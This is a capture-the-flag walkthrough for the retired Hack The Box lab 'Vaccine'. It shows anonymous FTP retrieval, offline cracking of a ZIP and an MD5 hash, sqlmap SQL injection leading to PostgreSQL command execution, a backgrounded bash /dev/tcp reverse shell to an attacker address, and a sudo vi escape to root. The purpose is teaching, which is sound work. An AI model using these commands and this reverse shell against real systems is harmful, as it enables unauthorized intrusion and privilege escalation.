---
title: Vaccine
tags:
  - Linux
  - Very Easy
  - Starting Point
date: 2026-11-25
techniques: FTP anónimo · ZIP/MD5 cracking · SQLi PostgreSQL · sudo vi (GTFOBins)
---

# Vaccine — Hack The Box (Starting Point, Tier 2 · Linux)

## Summary
Vaccine is a Linux box that chains several beginner-friendly but realistic
weaknesses: an anonymous FTP server leaking a password-protected backup, a
crackable ZIP and MD5 hash, a SQL injection in an admin dashboard that leads to
command execution on a PostgreSQL server, and finally a `sudo` misconfiguration
that lets a low-privileged user escape `vi` to root. It is a great exercise in
credential reuse and in understanding *how* an exploitation shell is spawned.

## Concepts & tools
- `nmap` service enumeration (custom wrapper: `htb-scaffolder`).
- Anonymous FTP access and binary-mode file transfer.
- Offline password cracking: `zip2john` + `john`, and raw-MD5 cracking.
- Source-code review of a PHP login (`md5()` comparison).
- SQL injection with `sqlmap` against PostgreSQL (`--os-shell`, `COPY ... FROM PROGRAM`).
- Reverse shells: why a `COPY FROM PROGRAM` payload must be backgrounded.
- Shell stabilization vs. connection durability (and why to pivot to SSH).
- Privilege escalation via `sudo` + `vi` (GTFOBins).
- Credential reuse across services.

---

## 1. Enumeration

I started the box with my own tool, `htb-scaffolder`, which sets up the machine
workspace and runs the initial `nmap` scan.

```bash
git clone https://github.com/SPROMbash/htb-scaffolder.git
pipx install ./htb-scaffolder
htb-scaffolder --name Vaccine --ip 10.129.X.X
```

![Running htb-scaffolder and the initial nmap scan](images/01-scaffolder-nmap.png)

The scan reported three open TCP ports:

| Port | Service | Version |
|------|---------|---------|
| 21   | FTP     | vsftpd 3.0.3 |
| 22   | SSH     | OpenSSH |
| 80   | HTTP    | Apache (MegaCorp login page) |

Port 80 serves a **MegaCorp** login panel. More interestingly, the FTP service
on port 21 allows **anonymous login** and exposes a single file, `backup.zip`.

![FTP anonymous login allowed, backup.zip present](images/02-ftp-anon.png)

---

## 2. Foothold / Exploitation

### 2.1 Grab the backup over FTP

I logged in anonymously and downloaded the file. The key detail here is switching
to **binary mode** before the transfer — the server defaults to ASCII, which would
corrupt a `.zip`.

```bash
ftp 10.129.X.X
# user: anonymous  (empty password)
binary
get backup.zip
bye
```

### 2.2 Crack the ZIP

The archive is password-protected, so I extracted its hash and cracked it offline.

```bash
zip2john backup.zip > hash.txt
john hash.txt --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt
john hash.txt --show        # password: <REDACTED>
```

> Note: on Arch Linux `rockyou.txt` is not in the Kali/Parrot default path. It
> ships with the `seclists` package under
> `/usr/share/seclists/Passwords/Leaked-Databases/`.

```bash
unzip -P '<REDACTED>' backup.zip   # -> index.php, style.css
```

### 2.3 Read the source and crack the admin hash

`index.php` is the backend of the MegaCorp login. It compares the submitted
password as an **MD5 hash**:

```php
if ($_POST['username'] === 'admin' && md5($_POST['password']) === "<REDACTED_MD5>") {
    $_SESSION['login'] = "true";
    header("Location: dashboard.php");
}
```

![index.php showing the admin user and the hardcoded MD5](images/03-index-php.png)

So I cracked that MD5 against the same wordlist:

```bash
echo '<REDACTED_MD5>' > md5.txt
john --format=raw-md5 --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt md5.txt
john --format=raw-md5 --show md5.txt   # password: <REDACTED>
```

With `admin:<REDACTED>` I logged in at `http://10.129.X.X/` and reached
`dashboard.php`.

### 2.4 SQL injection on the dashboard

The dashboard has a **search** field, reflected in the URL as
`dashboard.php?search=...`. Submitting a single quote (`'`) breaks the page,
confirming the parameter is injectable.

Because the dashboard requires an authenticated session, `sqlmap` needs the
session cookie — otherwise it is redirected to the login page and reports the
parameter as "not injectable".

```bash
sqlmap -u "http://10.129.X.X/dashboard.php?search=test" \
  --cookie="PHPSESSID=<REDACTED>" \
  -p search --batch --os-shell
```

![sqlmap identifying PostgreSQL and the current user as DBA](images/04-sqlmap-dbms.png)

`sqlmap` fingerprinted the backend as **PostgreSQL**, confirmed the current DB
user is a **DBA**, and used `COPY ... FROM PROGRAM` to obtain OS command
execution. `whoami` returned `postgres` — this is our foothold.

![os-shell running as the postgres user](images/05-os-shell-whoami.png)

### 2.5 Upgrading to a reverse shell — and why it kept breaking

The `os-shell` is blind and uncomfortable, so I tried to upgrade to a reverse
shell. This is where I spent most of my time, and the reason is worth
documenting because it is a common beginner trap.

**First attempt — it hangs:**

```bash
# in os-shell>
bash -c 'bash -i >& /dev/tcp/10.10.X.X/443 0>&1'
```

`sqlmap` froze and eventually reported `connection timed out to the target URL`.

**Why it breaks:** `COPY ... FROM PROGRAM` works by having PostgreSQL run the
command **and wait for it to finish** before returning the HTTP response. An
interactive reverse shell (`bash -i`) *never* finishes — it stays open waiting
for input. So PostgreSQL waits forever, the HTTP request times out, and `sqlmap`
gives up. The exploit is fine; the payload simply never returns control.

**The fix — run the shell as a background process:**

```bash
# in os-shell>
bash -c "bash -i >& /dev/tcp/10.10.X.X/443 0>&1 &"
```

The only change is the trailing `&` **inside the quotes**. Now the interactive
bash is detached into the background, so the outer command (the one PostgreSQL
is actually waiting on) returns almost instantly, while the reverse shell
connects back on its own.

Two more things that cost me time:
- The listener on port **443** needs root, because ports below 1024 are
  privileged (`sudo nc -lvnp 443`, or just use a high port like 4444).
- The listener and `sqlmap` must run in **separate terminals** — one blocks the
  other if they share a shell.

```bash
# attacker, dedicated terminal
sudo nc -lvnp 443
```

The connection came back as `postgres@vaccine`.

---

## 3. Privilege Escalation

### 3.1 The unstable-shell problem (and the real fix)

The reverse shell was technically working but kept dropping every few minutes,
with corrupted input (commands "typing themselves", a stray `exit`). The usual
stabilization did not solve it:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z ; stty raw -echo ; fg ; export TERM=xterm
```

**Why stabilization was not enough:** `pty.spawn` + `stty raw -echo` only fix the
*terminal behavior* (echo, arrow keys, Ctrl-C). They do **not** make the
connection durable. This shell was spawned by `COPY FROM PROGRAM` as a child of
the PostgreSQL backend handling a web request; when that short-lived context is
reaped or times out, it takes the child shell down with it — stabilized or not.

**The real fix:** I already had valid PostgreSQL credentials (found in the next
step) and **port 22 was open**. There was no reason to keep fighting an
exploitation shell — I could just SSH in and get a proper, persistent TTY:

```bash
ssh postgres@10.129.X.X      # password: <REDACTED>
```

This gave a stable shell with working copy/paste, where `sudo` and `vi` behave
normally. **Lesson: once you have credentials and a remote-access service is
open, pivot to it instead of babysitting a fragile shell.**

### 3.2 Finding the credentials and the sudo rule

The web app's database connection string leaks credentials in plain text:

```bash
cat /var/www/html/dashboard.php
# $conn = pg_connect("host=localhost port=5432 dbname=carsdb user=postgres password=<REDACTED>");
```

The user flag is readable by `postgres`:

```bash
find / -name user.txt 2>/dev/null
# -> /var/lib/postgresql/user.txt   (flag value: <REDACTED>)
```

Checking `sudo` privileges (passing the password via stdin because the raw
reverse shell had no real TTY at this point):

```bash
echo '<REDACTED>' | sudo -S -l
```

![sudo -l showing vi allowed as root on pg_hba.conf](images/06-sudo-l.png)

```
User postgres may run the following commands on vaccine:
    (ALL) /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

### 3.3 Escape vi to root

`postgres` can run `vi` as root over `pg_hba.conf`. `vi` can spawn a shell from
within the editor (`:!command`), and because it runs under `sudo`, that shell is
**root** (classic GTFOBins technique).

From the stable SSH session:

```bash
sudo vi /etc/postgresql/11/main/pg_hba.conf
# then, inside vi:
:!/bin/bash
```

```bash
id        # uid=0(root) gid=0(root) groups=0(root)
cat /root/root.txt   # flag value: <REDACTED>
```

Rooted.

---

## Lessons learned
- A reverse shell delivered through `COPY ... FROM PROGRAM` must be **backgrounded
  with `&`**, or the HTTP request hangs waiting for a shell that never returns.
- **Stabilizing a shell fixes the terminal, not the connection.** A shell born
  from a web-request-spawned process is fragile by nature and will keep dropping.
- When you have valid credentials and a remote-access service (SSH) is open,
  **use it** — it is faster and far more reliable than an exploitation shell.
- **Credential reuse is everywhere:** the database password also worked for the
  system user over SSH and for `sudo`.
- Listeners on ports below 1024 need root; pick a high port to avoid the issue.

---

## Appendix — screenshot filenames expected by this README
Drop your captures in `machines/vaccine/images/` with these names:
- `01-scaffolder-nmap.png` — htb-scaffolder + nmap (ports 21/22/80).
- `02-ftp-anon.png` — anonymous FTP / backup.zip listing.
- `03-index-php.png` — index.php with the admin user and MD5 (hash can stay, it is already cracked and the box is retired — but blur it if you prefer).
- `04-sqlmap-dbms.png` — sqlmap reporting PostgreSQL + DBA.
- `05-os-shell-whoami.png` — os-shell `whoami` -> postgres.
- `06-sudo-l.png` — `sudo -l` output (vi on pg_hba.conf). Make sure no password is visible in the screenshot.
